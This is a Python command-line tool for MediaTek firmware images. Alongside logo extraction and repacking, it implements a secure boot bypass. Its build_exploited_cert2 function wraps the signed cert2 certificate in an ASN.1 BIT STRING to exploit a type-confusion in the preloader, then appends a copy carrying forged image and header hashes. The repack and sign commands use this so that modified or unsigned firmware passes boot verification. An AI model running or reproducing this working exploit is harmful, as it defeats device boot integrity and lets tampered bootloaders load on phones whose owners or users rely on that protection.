#!/usr/bin/env python3
import sys
import struct
import hashlib

# =========================
# Constants
# =========================
OID_IMAGE = b'\x06\x07\x60\x86\x76\x93\x16\x02\x01'
OID_HEADER = b'\x06\x07\x60\x86\x76\x93\x16\x02\x04'
MTK_OID_PREFIX = b'\x60\x86\x76\x93\x16'


# =========================
# ASN.1 helpers
# =========================
def parse_length(data, offset):
    first = data[offset]
    if first < 0x80:
        return first, 1
    elif first == 0x81:
        return data[offset + 1], 2
    elif first == 0x82:
        return struct.unpack(">H", data[offset + 1:offset + 3])[0], 3
    else:
        raise ValueError("Unsupported ASN.1 length")


# =========================
# Find real cert2
# =========================
def find_cert2(data):
    candidates = []

    for i in range(len(data) - 4096, len(data) - 4):
        if data[i] == 0x30 and data[i + 1] == 0x82:
            length = struct.unpack(">H", data[i + 2:i + 4])[0]
            total = 4 + length

            if i + total <= len(data):
                chunk = data[i:i + total]

                # must contain MediaTek OID
                if MTK_OID_PREFIX in chunk:
                    candidates.append((i, total))

    if not candidates:
        return None

    # pick closest to EOF
    return max(candidates, key=lambda x: x[0])


# =========================
# Locate hash offsets
# =========================
def find_hash_offsets(data):
    def find_after_oid(oid):
        pos = data.rfind(oid)
        if pos == -1:
            return None

        pos += len(oid)

        if data[pos] != 0x03:  # BIT STRING
            return None

        # skip tag + len + unused bits byte
        return pos + 3

    return find_after_oid(OID_IMAGE), find_after_oid(OID_HEADER)


# =========================
# Extract hashes
# =========================
def extract_hashes(data):
    img_off, hdr_off = find_hash_offsets(data)

    if img_off is None or hdr_off is None:
        return None, None

    image_hash = data[img_off:img_off + 32].hex()
    header_hash = data[hdr_off:hdr_off + 32].hex()

    return image_hash, header_hash


# =========================
# Find content region
# =========================
def parse_mtk_partitions(data):
    """
    Parses an MTK image into a list of partitions.
    Each partition is a tuple: (offset, size, name)
    """
    offsets = [i for i in range(len(data)-4) if data[i:i+4] == b'\x88\x16\x88\x58']
    partitions = []
    
    for o in offsets:
        size = struct.unpack('<I', data[o+4:o+8])[0]
        name = data[o+8:o+40].decode('ascii', errors='ignore').strip('\x00')
        partitions.append({'offset': o, 'size': size, 'name': name})
        
    return partitions

def find_content_end(data):
    partitions = parse_mtk_partitions(data)
    
    # The first partition content size
    if partitions:
        return partitions[0]['offset'] + 512 + partitions[0]['size']
        
    # Fallback to old heuristic
    print("Warning: MTK magic 0x58881688 not found, falling back to heuristic.")
    pos = data.find(b'cert1\x00\x00\x00')
    if pos != -1:
        subhdr_start = pos - 8
        if data[subhdr_start:subhdr_start+4] == b'\x88\x16\x88\x58':
            return subhdr_start
            
    pos = data.find(b'cert2\x00\x00\x00')
    if pos != -1:
        subhdr_start = pos - 8
        if data[subhdr_start:subhdr_start+4] == b'\x88\x16\x88\x58':
            return subhdr_start

    for i in range(len(data) - 4096, 512, -1):
        if data[i] == 0x30 and data[i + 1] == 0x82:
            if b'\x60\x86\x76\x93\x16' in data[i:i+256]:  # MTK_OID_PREFIX
                return i
    return None


# =========================
# Verify hashes
# =========================
def verify(data):
    image_hash, header_hash = extract_hashes(data)

    if not image_hash:
        print("[-] Could not extract hashes")
        return

    content_start = 512
    content_end = find_content_end(data)

    calc_header = hashlib.sha256(data[:512]).hexdigest()
    calc_image = hashlib.sha256(data[content_start:content_end]).hexdigest()

    print("\n=== Verification ===")
    print(f"Stored header : {header_hash}")
    print(f"Computed header: {calc_header}")
    print(f"Match: {header_hash == calc_header}")

    print()

    print(f"Stored image  : {image_hash}")
    print(f"Computed image : {calc_image}")
    print(f"Match: {image_hash == calc_image}")


def png_to_raw(png_path, raw_path, out_path):
    from PIL import Image
    import os

    img = Image.open(png_path)
    width, height = img.size
    
    expected_size = os.path.getsize(raw_path)
    bpp = expected_size // (width * height)

    if bpp == 4:
        # Convert to BGRA
        if img.mode != 'RGBA':
            img = img.convert('RGBA')
        r, g, b, a = img.split()
        img_bgra = Image.merge('RGBA', (b, g, r, a))
        raw_data = img_bgra.tobytes("raw", "RGBA")
    else:
        # Convert to RGB565 (BGR;16)
        if img.mode != 'RGB':
            img = img.convert('RGB')
        # PIL can save BGR;16 via tobytes
        raw_data = img.tobytes("raw", "BGR;16")

    # Pad or truncate raw data to exactly match standard size
    if len(raw_data) > expected_size:
        raw_data = raw_data[:expected_size]
    elif len(raw_data) < expected_size:
        raw_data += b'\x00' * (expected_size - len(raw_data))

    return raw_data

def rgba_to_bgra(img):
    from PIL import Image as _Image
    r, g, b, a = img.split()
    return _Image.merge("RGBA", (b, g, r, a))

def png_to_raw_fit(png_path, raw_path, target_bytes):
    """
    Compress img from png_path to a ZLIB stream that fits within target_bytes.
    Tries progressively more aggressive color reduction until it fits.
    Returns (bytes, strategy_name) or (None, None) if impossible.
    """
    import zlib as _zlib
    from PIL import Image as _Image

    # Use the PNG's own dimensions — don't infer from raw file size (can give h=0 for tiny images)
    img = _Image.open(png_path).convert("RGBA")
    w, h = img.size

    strategies = [
        ("full quality",   lambda i: i.convert("RGBA")),
        ("64 colors",      lambda i: i.convert("P", palette=_Image.ADAPTIVE, colors=64).convert("RGBA")),
        ("32 colors",      lambda i: i.convert("P", palette=_Image.ADAPTIVE, colors=32).convert("RGBA")),
        ("16 colors",      lambda i: i.convert("P", palette=_Image.ADAPTIVE, colors=16).convert("RGBA")),
        ("8 colors",       lambda i: i.convert("P", palette=_Image.ADAPTIVE, colors=8).convert("RGBA")),
        ("4 colors",       lambda i: _apply_4color_block(i)),
        ("2 colors",       lambda i: i.convert("P", palette=_Image.ADAPTIVE, colors=2).convert("RGBA")),
    ]

    for name, fn in strategies:
        candidate = fn(img)
        candidate = rgba_to_bgra(candidate)
        raw_bytes = candidate.tobytes()
        comp = _zlib.compress(raw_bytes, level=9)
        if target_bytes is None or len(comp) <= target_bytes:
            return comp, name

    return None, None


def _apply_4color_block(img):
    """Downsample 3x then upsample nearest-neighbor + 4-color palette for maximum compressibility."""
    from PIL import Image as _Image
    w, h = img.size
    pixels = img.load()
    # Clean background: anything near black -> pure black
    for y in range(h):
        for x in range(w):
            r, g, b, a = pixels[x, y]
            if a < 50 or (r < 15 and g < 15 and b < 15):
                pixels[x, y] = (0, 0, 0, 255)
    small = img.resize((w // 3, h // 3), _Image.Resampling.LANCZOS)
    small4 = small.convert("P", palette=_Image.ADAPTIVE, colors=4).convert("RGBA")
    return small4.resize((w, h), _Image.Resampling.NEAREST)


def repack_modifier(original):
    import os, zlib
    data = bytearray(original)

    pos = 0
    count = 0

    while pos < len(data) - 2:
        b1, b2 = data[pos], data[pos+1]
        if b1 == 0x78 and ((b1 * 256) + b2) % 31 == 0:
            try:
                dec = zlib.decompressobj()
                decompressed_data = dec.decompress(data[pos:])
                if decompressed_data:
                    comp_len = len(data[pos:]) - len(dec.unused_data)

                    png_path = f"out/img_{count:02d}.raw.png"
                    raw_path = f"out/img_{count:02d}.raw"

                    if os.path.exists(png_path) and os.path.exists(raw_path):
                        print(f"[*] Repacking {png_path}...")
                        new_comp, strategy = png_to_raw_fit(png_path, raw_path, comp_len)

                        if new_comp is None:
                            print(f"  [-] ERROR: img_{count:02d} cannot be compressed to fit {comp_len} bytes even with maximum reduction. Keeping original.")
                        else:
                            padded_comp = new_comp + b"\xff" * (comp_len - len(new_comp))
                            data[pos:pos+comp_len] = padded_comp
                            print(f"  [+] Injected ({len(new_comp)} bytes + {comp_len-len(new_comp)} padding) [{strategy}]")

                    count += 1
                    pos += comp_len
                    continue
            except zlib.error:
                pass
        pos += 1

    return bytes(data)

def _repack_modifier_inplace(original):
    """Fallback: in-place ZLIB stream replacement for unknown logo formats."""
    import os, zlib
    from PIL import Image as _Image
    data = bytearray(original)
    pos = 0
    count = 0
    while pos < len(data) - 2:
        b1, b2 = data[pos], data[pos+1]
        if b1 == 0x78 and ((b1 * 256) + b2) % 31 == 0:
            try:
                dec = zlib.decompressobj()
                dec.decompress(data[pos:])
                comp_len = len(data[pos:]) - len(dec.unused_data)
                png_path = f"out/img_{count:02d}.raw.png"
                raw_path = f"out/img_{count:02d}.raw"
                if os.path.exists(png_path) and os.path.exists(raw_path):
                    print(f"[*] Repacking {png_path} (in-place)...")
                    img = _Image.open(png_path).convert("RGBA")
                    new_comp = zlib.compress(img.tobytes(), level=9)
                    if len(new_comp) > comp_len:
                        print(f"  [-] Too large ({len(new_comp)} > {comp_len}), keeping original")
                    else:
                        padded = new_comp + b"\xff" * (comp_len - len(new_comp))
                        data[pos:pos+comp_len] = padded
                        print(f"  [+] Injected ({len(new_comp)} + {comp_len-len(new_comp)} pad)")
                count += 1
                pos += comp_len
                continue
            except zlib.error:
                pass
        pos += 1
    return bytes(data)

def build_exploited_cert2(original_cert2, new_img_hash, new_hdr_hash):
    OID_IMAGE = b'\x06\x07\x60\x86\x76\x93\x16\x02\x01'
    OID_HEADER = b'\x06\x07\x60\x86\x76\x93\x16\x02\x04'

    def make_asn1_len(length):
        if length < 0x80:
            return bytes([length])
        elif length <= 0xFF:
            return b'\x81' + bytes([length])
        else:
            import struct
            return b'\x82' + struct.pack(">H", length)

    # Pass 1 target: wrapping original cert2 in a BIT STRING tag (0x03)
    # The preloader explicitly skips the unused bits byte for tag 3 in mode 1:
    # `if (tag == 3) { bytes_consumed = *out_len_bytes + 2; }`
    bit_string_payload = b'\x00' + original_cert2
    pass1_target = b'\x03' + make_asn1_len(len(bit_string_payload)) + bit_string_payload
    
    # Pass 2 target: exact copy of cert2 but hashes replaced
    pass2_target = bytearray(original_cert2)
    
    def replace_hash(target_array, oid, new_hash):
        pos = target_array.find(oid)
        if pos != -1:
            pos += len(oid)
            # Next is BIT STRING tag + len + unused_bits
            if target_array[pos] == 0x03:
                pos += 3
                # Fix slicing bytearray type hint issues
                for i in range(32):
                    target_array[pos+i] = new_hash[i]
                
    replace_hash(pass2_target, OID_IMAGE, new_img_hash)
    replace_hash(pass2_target, OID_HEADER, new_hdr_hash)
    
    return bytes(pass1_target) + bytes(pass2_target)


# =========================
# Repacker
# =========================
def repack(input_path, output_path):
    data = bytearray(open(input_path, "rb").read())

    # Determine content boundary and cert2 ASN.1 source from MTK sub-partition structure.
    # For SIGNED files (cert1/cert2 sub-partitions present):
    #   - content_end  = cert1 sub-partition offset  (body ends here, matches what LK/Preloader hashes)
    #   - original_cert2 = ASN.1 blob from cert2 sub-partition directly
    #   This avoids find_cert2() which searches for SEQUENCE near EOF and finds the wrong inner cert.
    # For UNSIGNED / raw files: fall back to heuristics as before.
    parts = parse_mtk_partitions(data)
    cert1_part = next((p for p in parts if "cert1" in p["name"]), None)
    cert2_part = next((p for p in parts if "cert2" in p["name"]), None)

    img_off, hdr_off = find_hash_offsets(data)
    if img_off is None or hdr_off is None:
        print("[-] Failed to locate hash fields")
        return

    content_start = 512

    if cert1_part and cert2_part:
        content_end = cert1_part["offset"]
        c2_asn1_start = cert2_part["offset"] + 512
        original_cert2 = bytes(data[c2_asn1_start : c2_asn1_start + cert2_part["size"]])
        print("[+] Signed input: cert1@" + hex(cert1_part["offset"]) + " cert2 ASN1@" + hex(c2_asn1_start))
    else:
        content_end = find_content_end(data)
        if content_end is None:
            print("[-] Failed to find content boundary")
            return
        c2_info = find_cert2(data)
        if not c2_info:
            print("[-] Could not find original cert2")
            return
        c2_asn1_start, c2_sz = c2_info
        original_cert2 = bytes(data[c2_asn1_start : c2_asn1_start + c2_sz])
        print("[+] Unsigned input: cert2@" + hex(c2_asn1_start))

    # Guard: cert2[0] == 0x03 means BIT STRING wrapper already present = already exploited file.
    if original_cert2[0] == 0x03:
        print("[-] ERROR: cert2 already has BIT STRING wrapper (already exploited).")
        print("[-] Use the ORIGINAL signed firmware as input, not a previously repacked file.")
        return

    print("[+] Content range: " + hex(content_start) + " - " + hex(content_end))

    original_body = bytes(data[content_start:content_end])
    modified_body = repack_modifier(original_body)

    if modified_body == original_body:
        print("[+] Body unchanged (no modifications needed)")

    size_changed = len(modified_body) != len(original_body)
    if size_changed:
        print("[+] Body size changed: " + str(len(original_body)) + " -> " + str(len(modified_body)) + " bytes")

    # Rebuild file: header (512 bytes) + modified_body + cert1 bytes + cert2 sub-header + exploited cert2
    new_header = bytearray(data[:512])
    # Update the outer image size field (bytes 4-8) if body size changed
    if size_changed:
        struct.pack_into("<I", new_header, 4, len(modified_body))

    # Keep cert1 bytes exactly as-is (cert1 sub-header 512 bytes + cert1 ASN.1)
    if cert1_part and cert2_part:
        cert1_bytes = bytes(data[cert1_part["offset"]:cert2_part["offset"]])
        cert2_subhdr = bytearray(data[cert2_part["offset"]:c2_asn1_start])
    else:
        cert1_bytes = b""
        cert2_subhdr = bytearray()

    # Recompute hashes over the NEW header and NEW body
    new_header_hash = hashlib.sha256(bytes(new_header)).digest()
    new_image_hash  = hashlib.sha256(modified_body).digest()

    print("[+] New header hash: " + new_header_hash.hex())
    print("[+] New image hash : " + new_image_hash.hex())

    # Build the CVE Exploit Cert2 payload
    exploited_cert2 = build_exploited_cert2(original_cert2, new_image_hash, new_header_hash)

    # Update cert2 sub-header size field
    cert2_label = b"cert2\x00\x00\x00"
    label_pos = cert2_subhdr.find(cert2_label)
    if label_pos != -1:
        subhdr_start = label_pos - 8
        if cert2_subhdr[subhdr_start:subhdr_start+4] == b"\x88\x16\x88\x58":
            struct.pack_into("<I", cert2_subhdr, subhdr_start+4, len(exploited_cert2))

    # Assemble final output
    output = bytes(new_header) + modified_body + cert1_bytes + bytes(cert2_subhdr) + exploited_cert2

    with open(output_path, "wb") as f:
        f.write(output)

    print("[+] Injected Secure Boot Bypass payload (Type-Confusion Cert2)")
    print("[+] Output size: " + str(len(output)) + " bytes (original: " + str(len(data)) + ")")
    print("[+] Repacked -> " + output_path)


def sign(unsigned_path, original_path, output_path, hash_mode='cert1'):
    print(f"[*] Loading unsigned payload: {unsigned_path}")
    data_unsigned = bytearray(open(unsigned_path, "rb").read())
    
    print(f"[*] Loading original working firmware: {original_path}")
    data_orig = bytearray(open(original_path, "rb").read())

    # 1. Parse Original partitions
    orig_parts = parse_mtk_partitions(data_orig)
    if not orig_parts or len(orig_parts) < 3:
        print("[-] Could not find expected partitions (target + cert1 + cert2) in original firmware.")
        return
        
    # Find cert1 and cert2 for the very first partition
    cert1_part = next((p for p in orig_parts if 'cert1' in p['name']), None)
    cert2_part = next((p for p in orig_parts if 'cert2' in p['name']), None)
    
    if not cert1_part or not cert2_part:
        print("[-] Could not locate cert1 or cert2 in the original image.")
        return

    # 2. Extract certs block for the first partition
    cert1_offset = cert1_part['offset']
    cert2_offset = cert2_part['offset']
    cert2_asn1_offset = cert2_offset + 512 
    cert2_asn1_size = cert2_part['size']
    original_cert2 = data_orig[cert2_asn1_offset:cert2_asn1_offset+cert2_asn1_size]

    # Everything from cert1 up to the start of cert2's ASN.1 blob is the "prefix"
    certs_prefix = bytearray(data_orig[cert1_offset:cert2_asn1_offset])

    # 3. Determine where the rest of the image starts
    # Some images have appended data (like lk_main_dtb).
    # Those appear AFTER cert2. Let's find the first partition that is AFTER cert2.
    next_part_offset = len(data_orig)
    for p in orig_parts:
        if p['offset'] > cert2_offset:
            next_part_offset = min(next_part_offset, p['offset'])
            
    rest_of_image = data_orig[next_part_offset:]

    # 4. Truncate unsigned payload to just the first partition's content
    # We need cert1_offset from the UNSIGNED file because Preloader hashes [512:cert1_offset]
    # (including any alignment padding between body end and cert1), not [512:512+size_field]
    unsig_parts = parse_mtk_partitions(data_unsigned)
    unsig_cert1 = next((p for p in unsig_parts if 'cert1' in p['name']), None)
    
    if unsig_parts:
        if unsig_cert1:
            # Use cert1_offset as the image body boundary (matches what Preloader hashes)
            first_part_end = unsig_cert1['offset']
            print(f"[+] Truncating unsigned payload at cert1 offset {hex(first_part_end)} (matches Preloader hash boundary)")
        else:
            # Fall back: end of first partition body
            first_part_end = unsig_parts[0]['offset'] + 512 + unsig_parts[0]['size']
            print(f"[+] Truncating unsigned payload at {hex(first_part_end)} based on MTK header (no cert1 found)")
        content = data_unsigned[:first_part_end]
    else:
        end_unsigned = find_content_end(data_unsigned)
        if end_unsigned is not None:
            print(f"[+] Truncating unsigned payload at {hex(end_unsigned)} based on heuristic")
            content = data_unsigned[:end_unsigned]
        else:
            content = data_unsigned

    print(f"[+] Unsigned content size: {len(content)} bytes")

    # 5. Calculate new hashes for the unsigned content
    # MTK images have a 512-byte header followed by the image data.
    # Two possible hash boundaries depending on device/bootloader:
    #   'cert1' mode: hashes [512:cert1_offset] including any alignment padding (for Preloader verification)
    #   'size'  mode: hashes [512:512+size_field] exact body only (for BL2_EXT verification)
    lk_size_field = struct.unpack('<I', bytes(data_unsigned[4:8]))[0]
    size_end = 512 + lk_size_field
    cert1_end = unsig_cert1['offset'] if unsig_cert1 else size_end
    gap = cert1_end - size_end
    print(f"[+] LK size field: {lk_size_field} (body ends at {hex(size_end)})")
    print(f"[+] Cert1 offset:  {hex(cert1_end)} (gap: {gap} bytes)")

    new_header_hash = hashlib.sha256(content[:512]).digest()

    if hash_mode == 'size':
        print(f"[+] Hash mode: 'size' -> sha256([512:{hex(size_end)}]) i.e. exact body (BL2_EXT style)")
        new_image_hash = hashlib.sha256(content[512:size_end]).digest()
    else:  # 'cert1'
        print(f"[+] Hash mode: 'cert1' -> sha256([512:{hex(cert1_end)}]) incl. padding (Preloader style)")
        new_image_hash = hashlib.sha256(content[512:cert1_end]).digest()

    print(f"[+] Computed new header hash: {new_header_hash.hex()}")
    print(f"[+] Computed new image hash : {new_image_hash.hex()}")

    # 6. Build exploited cert2
    exploited_cert2 = build_exploited_cert2(original_cert2, new_image_hash, new_header_hash)

    # 7. Update cert2 subheader size in the prefix
    cert2_label = b'cert2\x00\x00\x00'
    label_pos = certs_prefix.find(cert2_label)
    if label_pos != -1:
        subhdr_start = label_pos - 8
        if certs_prefix[subhdr_start:subhdr_start+4] == b'\x88\x16\x88\x58':
            new_size = len(exploited_cert2)
            struct.pack_into("<I", certs_prefix, subhdr_start+4, new_size)
    else:
        print("[-] Warning: cert2 subheader label not found in prefix.")
        
    # Calculate padding between the first partition's unaligned content and cert1's header.
    rem_content = len(content) % 16
    padding_before_certs = b'\x00' * ((16 - rem_content) if rem_content != 0 else 0)

    # Calculate padding between end of the new cert2 and the next partition.
    # The new exploited_cert2 size is what we use to figure out the alignment.
    # MTK partitions are aligned to a 16-byte boundary.
    end_of_new_cert2 = len(content) + len(padding_before_certs) + len(certs_prefix) + len(exploited_cert2)
    rem = end_of_new_cert2 % 16
    padding_len = (16 - rem) if rem != 0 else 0
    padding_bytes = b'\x00' * padding_len

    # 8. Assemble: [First Partition Content] + [Padding] + [Cert1 + Cert2 Header] + [Exploited Cert2] + [Padding] + [Appended Partitions (e.g. lk_main_dtb)]
    final_data = content + padding_before_certs + certs_prefix + exploited_cert2 + padding_bytes + rest_of_image
    with open(output_path, "wb") as f:
        f.write(final_data)
        
    print(f"[+] Successfully structured payload for MTK image with {len(orig_parts)} partitions.")
    print(f"[+] Signed result written to {output_path}")

# =========================
# Info dump
# =========================
def info(data):
    magic = struct.unpack("<I", data[:4])[0]
    size_field = struct.unpack("<I", data[4:8])[0]

    print(f"[+] File size : {len(data)}")
    print(f"[+] Magic     : {hex(magic)}")
    print(f"[+] Size field: {size_field}")

    cert2 = find_cert2(data)

    if cert2:
        print(f"[+] cert2: offset={hex(cert2[0])}, size={cert2[1]}")
    else:
        print("[-] cert2 not found")

    image_hash, header_hash = extract_hashes(data)

    print("\n=== Extracted ===")
    print(f"Image hash : {image_hash}")
    print(f"Header hash: {header_hash}")
    

def find_logo_entries(data):
    """
    Deprecated in favor of ZLIB stream scanning.
    """
    pass

def extract_images(data, outdir="out"):
    import os, zlib
    os.makedirs(outdir, exist_ok=True)
    print(f"[+] Scanning {len(data)} bytes for ZLIB streams...")

    pos = 512
    count = 0
    found_any = False
    manual_guesses = {}

    while pos < len(data) - 2:
        # Check for valid zlib header: usually 0x78 followed by a byte such that (b1*256+b2)%31 == 0
        b1, b2 = data[pos], data[pos+1]
        if b1 == 0x78 and ((b1 * 256) + b2) % 31 == 0:
            try:
                dec = zlib.decompressobj()
                decompressed_data = dec.decompress(data[pos:])
                if decompressed_data:
                    found_any = True
                    raw_len = len(decompressed_data)
                    comp_len = len(data[pos:]) - len(dec.unused_data)
                    
                    path = os.path.join(outdir, f"img_{count:02d}.raw")
                    with open(path, "wb") as f:
                        f.write(decompressed_data)
                        
                    print(f"[+] Extracted {path} (ZLIB at {hex(pos)} | size: {comp_len} -> {raw_len} b)")
                    
                    # Auto convert to PNG
                    size = len(decompressed_data)
                    res = guess_resolution(size)
                    
                    if res:
                        try:
                            raw_to_png(path, res[0], res[1], res[2])
                            print(f"  [+] Auto-converted → {path}.png ({res[0]}x{res[1]} at {res[2]*8}-bit)")
                        except Exception as e:
                            print(f"  [-] Failed to convert: {e}")
                    elif size in manual_guesses:
                        w, h = manual_guesses[size]
                        try:
                            raw_to_png(path, w, h, 4)
                            print(f"  [+] Auto-converted → {path}.png ({w}x{h} at 32-bit) [auto-applied]")
                        except Exception as e:
                            pass
                    else:
                        print(f"  [-] Could not guess resolution for {path} ({size} bytes)")
                        ans = input("      Enter resolution (WxH) or press Enter to skip: ").strip()
                        if ans and 'x' in ans.lower():
                            try:
                                w, h = map(int, ans.lower().split('x'))
                                raw_to_png(path, w, h, 4)
                                manual_guesses[size] = (w, h)
                                print(f"  [+] Auto-converted → {path}.png ({w}x{h} at 32-bit)")
                            except Exception as e:
                                pass
                                
                    count += 1
                    pos += comp_len
                    continue
            except zlib.error:
                pass
        pos += 1

    if not found_any:
        print("[-] No ZLIB streams detected. Images may be uncompressed or using an unknown format.")

def raw_to_png(path, width, height, bpp=4):
    from PIL import Image

    with open(path, "rb") as f:
        data = f.read()

    expected_bytes = width * height * bpp
    if len(data) > expected_bytes:
        data = data[:expected_bytes]
    elif len(data) < expected_bytes:
        data = data + b'\x00' * (expected_bytes - len(data))

    if bpp == 4:
        # 32-bit BGRA (standard for modern 64-bit MTK)
        img = Image.frombuffer("RGBA", (width, height), data, "raw", "BGRA", 0, 1)
        img.save(path + ".png")
    else:
        # 16-bit RGB565 (standard for older MTK)
        img = Image.frombuffer("RGB", (width, height), data, "raw", "BGR;16", 0, 1)
        img.save(path + ".png")

def guess_resolution(size):
    widths = [480, 540, 720, 800, 1080, 1200, 1220, 1440, 1600]
    heights = [800, 854, 960, 1280, 1440, 1520, 1560, 1600, 1920, 2160, 2240, 2280, 2340, 2400, 2408, 2460, 2520, 2560, 2600, 2712, 2880, 2960, 3120, 3200]
    
    # 1. Check 32-bit algebraic (4 bytes per pixel)
    for w in widths:
        h = (size // 4) // w
        if w * h * 4 == size and 400 <= h <= 4000:
            if 1.2 <= h / w <= 3.0:
                return w, h, 4
            
    # 2. Check 16-bit algebraic (2 bytes per pixel)
    for w in widths:
        h = (size // 2) // w
        if w * h * 2 == size and 400 <= h <= 4000:
            if 1.2 <= h / w <= 3.0:
                return w, h, 2
            
    # 3. Check 32-bit fallback with padding
    for w in widths:
        for h in heights:
            if w * h * 4 <= size <= w * h * 4 + 4096:
                return w, h, 4
                
    # 4. Check 16-bit fallback with padding
    for w in widths:
        for h in heights:
            if w * h * 2 <= size <= w * h * 2 + 4096:
                return w, h, 2
                
    return None

# =========================
# CLI
# =========================
def main():
    import os
    if len(sys.argv) < 2:
        print("Usage:")
        print("  info   <file>")
        print("  verify <file>")
        print("  extract <file>         - Extarcts ZLIB streams and auto-converts to PNG")
        print("  repack <in> <out>      - Repacks modified PNGs from 'out' folder safely into firmware")
        print("  sign <unsigned> <orig> <out> - Signs an unsigned firmware using certs from original")
        return

    cmd = sys.argv[1]

    if cmd == "info":
        if len(sys.argv) < 3:
            print("Usage: info <file>")
            return
        data = open(sys.argv[2], "rb").read()
        info(data)

    elif cmd == "verify":
        if len(sys.argv) < 3:
            print("Usage: verify <file>")
            return
        data = open(sys.argv[2], "rb").read()
        verify(data)

    elif cmd == "repack":
        if len(sys.argv) < 4:
            print("Usage: repack <in> <out>")
            return
        repack(sys.argv[2], sys.argv[3])

    elif cmd == "extract":
        if len(sys.argv) < 3:
            print("Usage: extract <file>")
            return
        data = open(sys.argv[2], "rb").read()
        extract_images(data)

    elif cmd == "sign":
        if len(sys.argv) < 5:
            print("Usage: sign <unsigned.bin> <original.bin> <output.bin> [--hash-mode cert1|size]")
            print("  --hash-mode cert1  (default) sha256([512:cert1_offset]) incl. padding - for Preloader verification")
            print("  --hash-mode size            sha256([512:512+size_field]) exact body   - for BL2_EXT verification")
            return
        hash_mode = 'cert1'
        args = sys.argv[5:]
        if '--hash-mode' in args:
            idx = args.index('--hash-mode')
            if idx + 1 < len(args):
                hash_mode = args[idx + 1]
        sign(sys.argv[2], sys.argv[3], sys.argv[4], hash_mode=hash_mode)

    else:
        print("Unknown command")


if __name__ == "__main__":
    main()